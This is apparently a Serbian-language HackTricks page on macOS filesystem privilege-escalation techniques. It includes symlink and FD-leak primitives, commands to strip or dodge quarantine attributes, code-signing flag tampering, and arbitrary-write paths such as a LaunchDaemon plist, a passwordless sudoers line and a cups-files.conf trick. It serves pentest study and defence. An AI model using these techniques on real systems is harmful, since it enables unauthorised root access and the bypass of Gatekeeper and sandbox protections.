# <span class="translation-source-anchor" id="macos-fs-tricks"></span>Trikovi sa macOS sistemom datoteka

{{#include ../../../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="posix-permissions-combinations"></span>Kombinacije POSIX dozvola

Za **direktorijum**, tri bita dozvola znače nešto drugačije nego za običnu datoteku. `chmod(1)` naziva izvršni bit „**pretraživanje**“ kada se primeni na direktorijum:<sup>[[2]](#references)</sup>

> `0100` Za datoteke omogućava izvršavanje vlasniku. Za direktorijume omogućava vlasniku da ih **pretražuje** .

- **čitanje** – možete da **izlistate** stavke direktorijuma (prikažete njihova imena).
- **pisanje** – možete da **kreirate, preimenujete i brišete stavke** u direktorijumu. Imajte na umu da je ovo svojstvo *nadređenog* direktorijuma, a ne datoteke: možete da obrišete datoteku koju ne možete da čitate niti menjate, ako imate dozvolu za pisanje u njen nadređeni direktorijum.
  - Da biste obrisali **poddirektorijum** , on mora biti prazan, što zahteva dovoljno prava da se ukloni sve što se u njemu nalazi.
  - Ako direktorijum ima **sticky bit** (`S_ISVTX`, kao `/tmp`), ovo je ograničeno — POSIX navodi da proces tada može da uklanja ili preimenuje datoteke u njemu samo ako je njihov vlasnik, vlasnik direktorijuma ili ima odgovarajuće privilegije.<sup>[[1]](#references)</sup>
- **izvršavanje / pretraživanje** – imate **dozvolu za prolazak kroz** direktorijum. Razrešavanje putanje locira svaku komponentu „u direktorijumu koji određuje njena prethodna komponenta“, pa **gubitak prava za pretraživanje nad bilo kojom pojedinačnom komponentom prefiksa putanje čini sve ispod nje nedostupnim putem**, čak i ako je sama krajnja datoteka čitljiva svima.<sup>[[1]](#references)</sup>

### <span class="translation-source-anchor" id="dangerous-combinations"></span>Opasne kombinacije

**Kako prepisati datoteku/fasciklu u vlasništvu root-a**, ako:

- Vlasnik jednog **nadređenog direktorijuma** na putanji je korisnik
- Vlasnik jednog **nadređenog direktorijuma** na putanji je **grupa korisnika** koja ima **dozvolu za pisanje**
- **Grupa** korisnika ima **dozvolu za pisanje** u **datoteku**

Kod bilo koje od prethodnih kombinacija, napadač bi mogao da **ubaci** **simboličku/tvrdu vezu** na očekivanu putanju i tako dobije mogućnost privilegovanog proizvoljnog upisivanja.

### <span class="translation-source-anchor" id="folder-root-rx-special-case"></span>Poseban slučaj: fascikla R+X za root

Ovo neposredno proizlazi iz prethodno navedenog pravila razrešavanja putanje. Ako **direktorijum daje dozvole R+X samo root-u**, datoteke u njemu su svima ostalima nedostupne *putem putanje* — ali **bitovi dozvola samih datoteka i dalje mogu biti liberalni**. Jedina prepreka je direktorijum.

Dakle, svaki primitiv koji omogućava da se datoteka **iznese iz tog direktorijuma** — privilegovani proces koji **premešta/preimenuje/kopira** putanju koju je izabrao napadač na lokaciju kroz koju *možete* da prolazite — omogućava proizvoljno čitanje, bez potrebe da se zaobiđu dozvole same datoteke:

```bash
# Reproduce the primitive locally
sudo mkdir -p /tmp/locked && sudo chmod 700 /tmp/locked
sudo sh -c 'echo secret > /tmp/locked/data.txt; chmod 644 /tmp/locked/data.txt'

ls -l /tmp/locked/data.txt   # Permission denied: cannot even stat through the directory
cat /tmp/locked/data.txt     # Permission denied

# The file itself is mode 644 - only the parent directory's search bit blocks you.
sudo ls -l /tmp/locked/
```

Potražite privilegovane procese koji premeštaju datoteke (instalatore, rotatore evidencija, programe za prikupljanje podataka o padovima i dijagnostici, funkcije za pravljenje rezervnih kopija i „izvoz“) koji prihvataju izvornu putanju od korisnika sa nižim privilegijama.

## <span class="translation-source-anchor" id="symbolic-link--hard-link"></span>Simbolička veza / tvrda veza

### <span class="translation-source-anchor" id="permissive-filefolder"></span>Datoteka/fascikla sa permisivnim dozvolama

Ako privilegovani proces upisuje podatke u **datoteku** koju može da **kontroliše** **korisnik sa nižim privilegijama** ili koju je korisnik sa nižim privilegijama mogao **prethodno da kreira** . Корисник би могао само да **усмери на другу датотеку** помоћу симболичке или чврсте везе, а привилеговани процес би писао у ту датотеку.

Проверите и друге одељке у којима би нападач могао да **злоупотреби произвољно уписивање ради ескалације привилегија**.

### <span class="translation-source-anchor" id="open-o_nofollow"></span>Отвори `O_NOFOLLOW`

Према [`open(2)`](https://keith.github.io/xcode-man-pages/open.2.html): *„Ако се у масци користи `O_NOFOLLOW`, а циљна датотека прослеђена функцији `open()` представља симболичку везу, позив функције `open()` неће успети.“* Проверава се само **последња** компонента — свака **међукомпонента** се и даље разрешава и прати. Дакле, нападач и даље може да нападне програмера који је „заштитио“ упис помоћу `O_NOFOLLOW` тако што постави симболичку везу у било који **родитељски директоријум** путање до циља.<sup>[[3]](#references)</sup>

Иста man страница описује заставице које заиста отклањају овај недостатак:<sup>[[3]](#references)</sup>

- **`O_NOFOLLOW_ANY`** — *„ако је ... било која компонента путање прослеђене функцији `open()` симболичка веза, позив функције `open()` неће успети.“*
- **`O_RESOLVE_BENEATH`** — *„ако ... резолуција наведене путање изађе из директоријума повезаног са FD-ом, позив функције `openat()` неће успети.“*

У супротном, преостали начини да се спречи замена симболичке везе усред путање јесу `openat()` релативно у односу на FD директоријума који сте већ проверили или `realpath()` + поновна провера.

## .fileloc

Датотеке са екстензијом **`.fileloc`** могу да упућују на друге апликације или бинарне датотеке, па ће се при њиховом отварању покренути та апликација/бинарна датотека.\
Пример:

```xml
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE plist PUBLIC "-//Apple//DTD PLIST 1.0//EN" "http://www.apple.com/DTDs/PropertyList-1.0.dtd">
<plist version="1.0">
<dict>
    <key>URL</key>
    <string>file:///System/Applications/Calculator.app</string>
    <key>URLPrefix</key>
    <integer>0</integer>
</dict>
</plist>
```

## <span class="translation-source-anchor" id="file-descriptors"></span>Дескриптори датотека

### <span class="translation-source-anchor" id="leak-fd-no-o_cloexec"></span>Цурење FD-а (без `O_CLOEXEC`)

Ако позив функције `open` нема заставицу `O_CLOEXEC`, дескриптор датотеке наследиће процес-потомак. Дакле, ако привилеговани процес отвори привилеговану датотеку, а затим покрене процес под контролом нападача, нападач ће **наследити FD за привилеговану датотеку**.

Класичан пример је **`DYLD_PRINT_TO_FILE` LPE у OS X 10.10** ([SektionEins](https://www.sektioneins.de/en/blog/15-07-07-dyld_print_to_file_lpe.html)):<sup>[[4]](#references)</sup>

- `dyld` је уважавао `DYLD_PRINT_TO_FILE=/path` чак и у **ограниченим бинарним датотекама (suid root)**, јер је та променљива рашчлањена ван функције `processDyldEnvironmentVariable()`.
- Извршио је `open(loggingPath, O_WRONLY | O_CREAT | O_APPEND, 0644)`, чиме је **на произвољној путањи направио датотеку у власништву root-а**.
- FD **никада није затворен и није имао заставицу close-on-exec**, па је сваки потомак suid бинарне датотеке наследио **FD за упис у датотеку у власништву root-а**.
- Покретање, на пример, наредбе `DYLD_PRINT_TO_FILE=/etc/target suid_binary`, а затим очитавање броја наслеђеног FD-а у процесу-потомку омогућило је произвољно уписивање у датотеке у власништву root-а; `fcntl(fd, F_SETFL, 0)` је чак уклањао `O_APPEND` како би омогућио преписивање уместо додавања.

Исти образац се јавља кад год привилеговани процес отвори датотеку **пре** него што помоћу `exec` покрене нешто што ви контролишете (помоћне алатке, уређивачи налик `crontab`-у покренути преко `$EDITOR`, датотеке евиденције/отклањања грешака отворене помоћу путање из променљиве окружења...). Набројте FD-ове које сте наследили помоћу:

```bash
# From inside the child process
ls -l /dev/fd/
# or
lsof -p $$
```

Сваки FD већи од `2` који упућује на датотеку коју не можете сами да отворите представља могућност произвољног уписа (или читања).

## <span class="translation-source-anchor" id="avoid-quarantine-xattrs-tricks"></span>Избегавајте трикове са атрибутима quarantine

### <span class="translation-source-anchor" id="remove-it"></span>Уклоните га

```bash
xattr -d com.apple.quarantine /path/to/file_or_app
```

### <span class="translation-source-anchor" id="uchg--uchange--uimmutable-flag"></span>Ознака uchg / uchange / uimmutable

Ako datoteka/fascikla ima ovaj nepromenljivi atribut, neće biti moguće postaviti xattr na nju

```bash
echo asd > /tmp/asd
chflags uchg /tmp/asd # "chflags uchange /tmp/asd" or "chflags uimmutable /tmp/asd"
xattr -w com.apple.quarantine "" /tmp/asd
xattr: [Errno 1] Operation not permitted: '/tmp/asd'

ls -lO /tmp/asd
# check the "uchg" in the output
```

### <span class="translation-source-anchor" id="file-systems-without-xattr-support"></span>Sistemi datoteka bez podrške za xattr

Ne čuva svaki sistem datoteka koji macOS može da montira **proširene atribute** nativno. HFS+ i APFS ih čuvaju; **FAT32, exFAT i (većina) NFS montiranja ne** — macOS ih emulira tako što upisuje prateću datoteku **AppleDouble** pod nazivom `._<filename>` ([The Eclectic Light Company](https://eclecticlight.co/2018/01/12/which-file-systems-and-cloud-services-preserve-extended-attributes/)).<sup>[[5]](#references)</sup>

To je važno za karantin, jer xattr opstaje samo ako zaista može da se upiše **i ponovo pročita** sa istog volumena:

```bash
# Check whether a mount point round-trips xattrs at all
xattr -w com.apple.quarantine "0081;00000000;test;" /Volumes/SOMEUSB/file
xattr -p com.apple.quarantine /Volumes/SOMEUSB/file
ls -a /Volumes/SOMEUSB/          # look for the ._file AppleDouble companion
```

Ako se volumen kasnije čita putem koji zanemaruje prateću datoteku `._` (ili je prateća datoteka uklonjena/izbrisana), datoteka stiže **bez oznake karantina** — a nekvarantinska datoteka `.app` dovoljna je da zaobiđe App Sandbox, kao što je objašnjeno u [Otklanjanje grešaka i zaobilaženje macOS Sandbox-a](../macos-sandbox/macos-sandbox-debug-and-bypass/README.md#bypassing-quarantine-attribute).

### <span class="translation-source-anchor" id="writeextattr-acl-and-appledouble-quarantine-behavior"></span>Ponašanje writeextattr ACL-a i AppleDouble karantina

Primer ACL-a `writeextattr`, mehanizam AppleDouble `com.apple.acl.text` i postupke za pravljenje i proveru prateće datoteke potražite u odeljku [Reprodukcija zaobilaženja AppleDouble/ACL karantina](macos-appledouble-acl-quarantine-bypass.md).

## <span class="translation-source-anchor" id="bypass-signature-checks"></span>Zaobilaženje provera potpisa

### <span class="translation-source-anchor" id="bypass-platform-binaries-checks"></span>Zaobilaženje provera platformskih binarnih datoteka

Neke bezbednosne provere proveravaju da li je binarna datoteka **platformska binarna datoteka**, na primer da bi joj se omogućilo povezivanje sa XPC uslugom. Međutim, kao što je prikazano u zaobilaženju na adresi https://jhftss.github.io/A-New-Era-of-macOS-Sandbox-Escapes/, ovu proveru je moguće zaobići tako što se pribavi platformska binarna datoteka (poput /bin/ls) i ubaci eksploatacija preko dyld-a pomoću promenljive okruženja променљивом `DYLD_INSERT_LIBRARIES`.<sup>[[7]](#references)</sup>

### <span class="translation-source-anchor" id="bypass-flags-cs_require_lv-and-cs_forced_lv"></span>Zaobilaženje zastavica `CS_REQUIRE_LV` i `CS_FORCED_LV`

Binarna datoteka koja se izvršava može da izmeni sopstvene zastavice i zaobiđe provere, na primer ovako:<sup>[[7]](#references)</sup>

```c
// Code from https://jhftss.github.io/A-New-Era-of-macOS-Sandbox-Escapes/
int pid = getpid();
NSString *exePath = NSProcessInfo.processInfo.arguments[0];

uint32_t status = SecTaskGetCodeSignStatus(SecTaskCreateFromSelf(0));
status |= 0x2000; // CS_REQUIRE_LV
csops(pid, 9, &status, 4); // CS_OPS_SET_STATUS

status = SecTaskGetCodeSignStatus(SecTaskCreateFromSelf(0));
NSLog(@"=====Inject successfully into %d(%@), csflags=0x%x", pid, exePath, status);
```



## <span class="translation-source-anchor" id="bypass-code-signatures"></span>Zaobilaženje potpisa koda

Paketi sadrže datoteku **`_CodeSignature/CodeResources`** koja sadrži **heš** svake pojedinačne **datoteke** u **paketu**. Imajte na umu da je heš datoteke CodeResources takođe **ugrađen u izvršnu datoteku**, pa ni nju ne možemo menjati.

Međutim, postoje neke datoteke čiji se potpis ne proverava; one u plist-u imaju ključ omit, na primer:

```xml
<dict>
...
	<key>rules</key>
	<dict>
...
		<key>^Resources/.*\.lproj/locversion.plist$</key>
		<dict>
			<key>omit</key>
			<true/>
			<key>weight</key>
			<real>1100</real>
		</dict>
...
	</dict>
	<key>rules2</key>
...
		<key>^(.*/index.html)?\.DS_Store$</key>
		<dict>
			<key>omit</key>
			<true/>
			<key>weight</key>
			<real>2000</real>
		</dict>
...
		<key>^PkgInfo$</key>
		<dict>
			<key>omit</key>
			<true/>
			<key>weight</key>
			<real>20</real>
		</dict>
...
		<key>^Resources/.*\.lproj/locversion.plist$</key>
		<dict>
			<key>omit</key>
			<true/>
			<key>weight</key>
			<real>1100</real>
		</dict>
...
</dict>
```

Potpis resursa moguće je izračunati iz komandne linije pomoću:

```bash
openssl dgst -binary -sha1 /System/Cryptexes/App/System/Applications/Safari.app/Contents/Resources/AppIcon.icns | openssl base64
```

## <span class="translation-source-anchor" id="mount-dmgs"></span>Montiranje DMG datoteka

Korisnik može da montira prilagođenu DMG datoteku napravljenu čak i preko nekih postojećih fascikli. Ovako možete da napravite prilagođeni DMG paket sa sopstvenim sadržajem:

```bash
# Create the volume
hdiutil create /private/tmp/tmp.dmg -size 2m -ov -volname CustomVolName -fs APFS 1>/dev/null
mkdir /private/tmp/mnt

# Mount it
hdiutil attach -mountpoint /private/tmp/mnt /private/tmp/tmp.dmg 1>/dev/null

# Add custom content to the volume
mkdir /private/tmp/mnt/custom_folder
echo "hello" > /private/tmp/mnt/custom_folder/custom_file

# Detach it
hdiutil detach /private/tmp/mnt 1>/dev/null

# Next time you mount it, it will have the custom content you wrote

# You can also create a dmg from an app using:
hdiutil create -srcfolder justsome.app justsome.dmg
```

Обично macOS монтира диск тако што комуницира са Mach сервисом `com.apple.DiskArbitrarion.diskarbitrariond` (који обезбеђује `/usr/libexec/diskarbitrationd`). Ако се параметар `-d` дода у plist датотеку LaunchDaemons и систем поново покрене, логови ће се чувати у датотеци `/var/log/diskarbitrationd.log`.\
Међутим, могуће је користити алате као што су `hdik` и `hdiutil` за директну комуникацију са kext-ом `com.apple.driver.DiskImages`.

## <span class="translation-source-anchor" id="arbitrary-writes"></span>Произвољно уписивање

### <span class="translation-source-anchor" id="periodic-sh-scripts"></span>Периодичне sh скрипте

Ако би ваша скрипта могла да се тумачи као **shell скрипта** , могли бисте да препишете shell скрипту **`/etc/periodic/daily/999.local`** , која се покреће сваког дана.

Можете да **симулирате** извршавање ове скрипте помоћу: **`sudo periodic daily`**

### <span class="translation-source-anchor" id="daemons"></span>Демони

Напишите произвољни **LaunchDaemon** , на пример **`/Library/LaunchDaemons/xyz.hacktricks.privesc.plist`** , са plist-ом који извршава произвољну скрипту, на пример:

```xml
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE plist PUBLIC "-//Apple Computer//DTD PLIST 1.0//EN" "http://www.apple.com/DTDs/PropertyList-1.0.dtd">
<plist version="1.0">
    <dict>
        <key>Label</key>
        <string>com.sample.Load</string>
        <key>ProgramArguments</key>
        <array>
            <string>/Applications/Scripts/privesc.sh</string>
        </array>
        <key>RunAtLoad</key>
        <true/>
    </dict>
</plist>
```

Само генеришите скрипту `/Applications/Scripts/privesc.sh` са **командама** које желите да покренете као root.

### <span class="translation-source-anchor" id="sudoers-file"></span>Sudoers датотека

Ако имате **могућност произвољног уписивања**, могли бисте да направите датотеку у фасцикли **`/etc/sudoers.d/`** и доделите себи **sudo** привилегије.

### <span class="translation-source-anchor" id="path-files"></span>PATH датотеке

Датотека **`/etc/paths`** једно је од главних места која попуњавају променљиву окружења PATH. Морате бити root да бисте је преписали, али ако скрипта из **процеса са привилегијама** извршава неку **команду без пуне путање**, можда ћете моћи да је **отмете** изменом ове датотеке.

Такође можете да уписујете датотеке у **`/etc/paths.d`** да бисте учитали нове фасцикле у променљиву окружења `PATH`.

### cups-files.conf

Ова техника је коришћена у [овом опису](https://www.kandji.io/blog/macos-audit-story-part1).<sup>[[8]](#references)</sup>

Направите датотеку `/etc/cups/cups-files.conf` са следећим садржајем:

```
ErrorLog /etc/sudoers.d/lpe
LogFilePerm 777
<some junk>
```

Тиме ће се направити датотека `/etc/sudoers.d/lpe` са дозволама 777. Додатни бесмислени текст на крају служи за покретање креирања евиденције грешке.

Затим у датотеку `/etc/sudoers.d/lpe` упишите потребну конфигурацију за ескалацију привилегија, као што је `%staff ALL=(ALL) NOPASSWD:ALL`.

Затим поново измените датотеку `/etc/cups/cups-files.conf` тако да наведе `LogFilePerm 700`, како би нова sudoers датотека постала важећа позивањем `cupsctl`.

### <span class="translation-source-anchor" id="sandbox-escape"></span>Излазак из sandbox-а

Могуће је изаћи из macOS sandbox-а помоћу произвољног уписивања у FS. За неке примере погледајте страницу [Аутоматско покретање у macOS-у](../../../../macos-auto-start-locations.md), али уобичајен приступ је да се упише датотека са подешавањима Terminal-а у `~/Library/Preferences/com.apple.Terminal.plist` која покреће команду при покретању, а затим да се позове помоћу `open`.

## <span class="translation-source-anchor" id="generate-writable-files-as-other-users"></span>Kreirajte datoteke koje mogu da se menjaju u ime drugih korisnika

Veoma čest primitiv za eskalaciju privilegija jeste da **privilegovani proces kreira datoteku za vas** u direktorijumu koji kontrolišete, a zatim zadržite **dozvolu za pisanje** u tu datoteku. Potrebna su dva uslova:

1. Direktorijum čiji ste vlasnik (ili u kom možete da postavite **nasleđujuću ACL listu**), tako da sve što se u njemu kreira nasledi vaše dozvole.
2. Privilegovani/`suid` proces kome možete da odredite **gde** će kreirati datoteku — obično putem promenljive okruženja za otklanjanje grešaka/evidentiranje, konfiguracione datoteke ili XPC API-ja pomoćnog programa.

Deo sa **nasleđujućom ACL listom** omogućava vam da menjate kreiranu datoteku čak i kada je njen vlasnik drugi korisnik. Zastavice nasleđivanja `file_inherit` / `directory_inherit` opisane su u [`chmod(1)`](https://keith.github.io/xcode-man-pages/chmod.1.html):<sup>[[2]](#references)</sup>

```bash
DIRNAME=/tmp/inherit_test
mkdir -p "$DIRNAME"

# file_inherit + directory_inherit => everything created inside is writable by me
chmod +a "$(whoami) allow read,write,append,execute,readattr,writeattr,readextattr,writeextattr,chown,delete,writesecurity,readsecurity,list,search,add_file,add_subdirectory,delete_child,file_inherit,directory_inherit" "$DIRNAME"

ls -lde "$DIRNAME"   # confirm the ACE is present
```

Sada je svaka datoteka koju privilegovani proces kreira unutar direktorijuma `$DIRNAME` **podložna vašim izmenama**. Ako je taj direktorijum i lokacija koja se kasnije **izvršava kao root** (`/etc/periodic/*`, `/etc/cron.d`, `/etc/sudoers.d`, direktorijum LaunchDaemon-a...), ovo omogućava direktnu eskalaciju do root privilegija. U odeljcima [Datoteka Sudoers](#sudoers-file) i [cups-files.conf](#cups-filesconf) iznad pogledajte šta treba da upišete kada dobijete datoteku.

Detaljan primer čitavog lanca „promenljiva okruženja navede root proces da kreira datoteku, a FD procuri do vas“ potražite iznad, u odeljku [Curenje FD-a (bez `O_CLOEXEC`)](#leak-fd-no-o_cloexec).

## <span class="translation-source-anchor" id="posix-shared-memory"></span>POSIX deljena memorija

**POSIX deljena memorija** omogućava procesima u operativnim sistemima usaglašenim sa POSIX-om da pristupaju zajedničkoj memorijskoj oblasti, čime se omogućava brža komunikacija u odnosu na druge metode međuprocesne komunikacije. Podrazumeva kreiranje ili otvaranje objekta deljene memorije pomoću funkcije `shm_open()`, podešavanje njegove veličine pomoću funkcije `ftruncate()` i mapiranje u adresni prostor procesa pomoću funkcije `mmap()`. Procesi zatim mogu direktno da čitaju iz ove memorijske oblasti i upisuju u nju. Za upravljanje istovremenim pristupom i sprečavanje oštećenja podataka često se koriste mehanizmi sinhronizacije, kao što su muteksi ili semafori. Na kraju, procesi uklanjaju mapiranje i zatvaraju deljenu memoriju pomoću funkcija `munmap()` i `close()`, a po želji uklanjaju memorijski objekat pomoću funkcije `shm_unlink()`. Ovaj sistem je naročito efikasan za brzu i delotvornu IPC komunikaciju u okruženjima u kojima više procesa mora brzo da pristupa deljenim podacima.

<details>

<summary>Primer koda za proizvođača</summary>

```c
// gcc producer.c -o producer -lrt
#include <fcntl.h>
#include <sys/mman.h>
#include <sys/stat.h>
#include <unistd.h>
#include <stdio.h>
#include <stdlib.h>

int main() {
    const char *name = "/my_shared_memory";
    const int SIZE = 4096; // Size of the shared memory object

    // Create the shared memory object
    int shm_fd = shm_open(name, O_CREAT | O_RDWR, 0666);
    if (shm_fd == -1) {
        perror("shm_open");
        return EXIT_FAILURE;
    }

    // Configure the size of the shared memory object
    if (ftruncate(shm_fd, SIZE) == -1) {
        perror("ftruncate");
        return EXIT_FAILURE;
    }

    // Memory map the shared memory
    void *ptr = mmap(0, SIZE, PROT_READ | PROT_WRITE, MAP_SHARED, shm_fd, 0);
    if (ptr == MAP_FAILED) {
        perror("mmap");
        return EXIT_FAILURE;
    }

    // Write to the shared memory
    sprintf(ptr, "Hello from Producer!");

    // Unmap and close, but do not unlink
    munmap(ptr, SIZE);
    close(shm_fd);

    return 0;
}
```

</details>

<details>

<summary>Primer koda za potrošača</summary>

```c
// gcc consumer.c -o consumer -lrt
#include <fcntl.h>
#include <sys/mman.h>
#include <sys/stat.h>
#include <unistd.h>
#include <stdio.h>
#include <stdlib.h>

int main() {
    const char *name = "/my_shared_memory";
    const int SIZE = 4096; // Size of the shared memory object

    // Open the shared memory object
    int shm_fd = shm_open(name, O_RDONLY, 0666);
    if (shm_fd == -1) {
        perror("shm_open");
        return EXIT_FAILURE;
    }

    // Memory map the shared memory
    void *ptr = mmap(0, SIZE, PROT_READ, MAP_SHARED, shm_fd, 0);
    if (ptr == MAP_FAILED) {
        perror("mmap");
        return EXIT_FAILURE;
    }

    // Read from the shared memory
    printf("Consumer received: %s\n", (char *)ptr);

    // Cleanup
    munmap(ptr, SIZE);
    close(shm_fd);
    shm_unlink(name); // Optionally unlink

    return 0;
}

```

</details>

## <span class="translation-source-anchor" id="macos-guarded-descriptors"></span>MacOS zaštićeni deskriptori

**macOS zaštićeni deskriptori** su bezbednosna funkcija uvedena u macOS radi veće sigurnosti i pouzdanosti **operacija nad deskriptorima datoteka** u korisničkim aplikacijama. Ovi zaštićeni deskriptori omogućavaju povezivanje određenih ograničenja ili „zaštita“ sa deskriptorima datoteka, koja sprovodi jezgro.

Ova funkcija je naročito korisna za sprečavanje određenih vrsta bezbednosnih ranjivosti, kao što su **neovlašćen pristup datotekama** ili **trke**. Ove ranjivosti se javljaju, na primer, kada nit pristupa opisu datoteke i time **omogući drugoj ranjivoj niti da mu pristupi** ili kada ranjivi podređeni proces **nasledi** deskriptor datoteke. Neke funkcije povezane sa ovom mogućnošću su:

- `guarded_open_np`: Otvara deskriptor datoteke sa zaštitom
- `guarded_close_np`: Zatvara ga
- `change_fdguard_np`: Promena zastavica zaštite deskriptora (čak i uklanjanje zaštite)

## <span class="translation-source-anchor" id="references"></span>Literatura

- [1] [POSIX.1-2024 — Osnovne definicije, pogl. 4 (Dozvole za pristup datotekama, zaštita direktorijuma, razrešavanje putanja)](https://pubs.opengroup.org/onlinepubs/9799919799/basedefs/V1_chap04.html)
- [2] [Man stranica `chmod(1)`](https://keith.github.io/xcode-man-pages/chmod.1.html) (bit za pretragu/izvršavanje direktorijuma, zastavice nasleđivanja ACL-a)
- [3] [Man stranica `open(2)`](https://keith.github.io/xcode-man-pages/open.2.html) (`O_NOFOLLOW`, `O_NOFOLLOW_ANY`, `O_RESOLVE_BENEATH`)
- [4] [SektionEins - Lokalno podizanje privilegija u OS X 10.10 pomoću DYLD_PRINT_TO_FILE](https://www.sektioneins.de/en/blog/15-07-07-dyld_print_to_file_lpe.html) (procureli FD bez close-on-exec)
- [5] [The Eclectic Light Company - Koji sistemi datoteka i usluge u oblaku čuvaju proširene atribute?](https://eclecticlight.co/2018/01/12/which-file-systems-and-cloud-services-preserve-extended-attributes/)
- [7] [Mickey (Jhftss) - Nova era zaobilaženja macOS sandboxa](https://jhftss.github.io/A-New-Era-of-macOS-Sandbox-Escapes/)
- [8] [Kandji - Otkrivanje Apple ranjivosti: priča o reviziji diskarbitrationd i storagekitd, 1. deo](https://www.kandji.io/blog/macos-audit-story-part1)

{{#include ../../../../banners/hacktricks-training.md}}
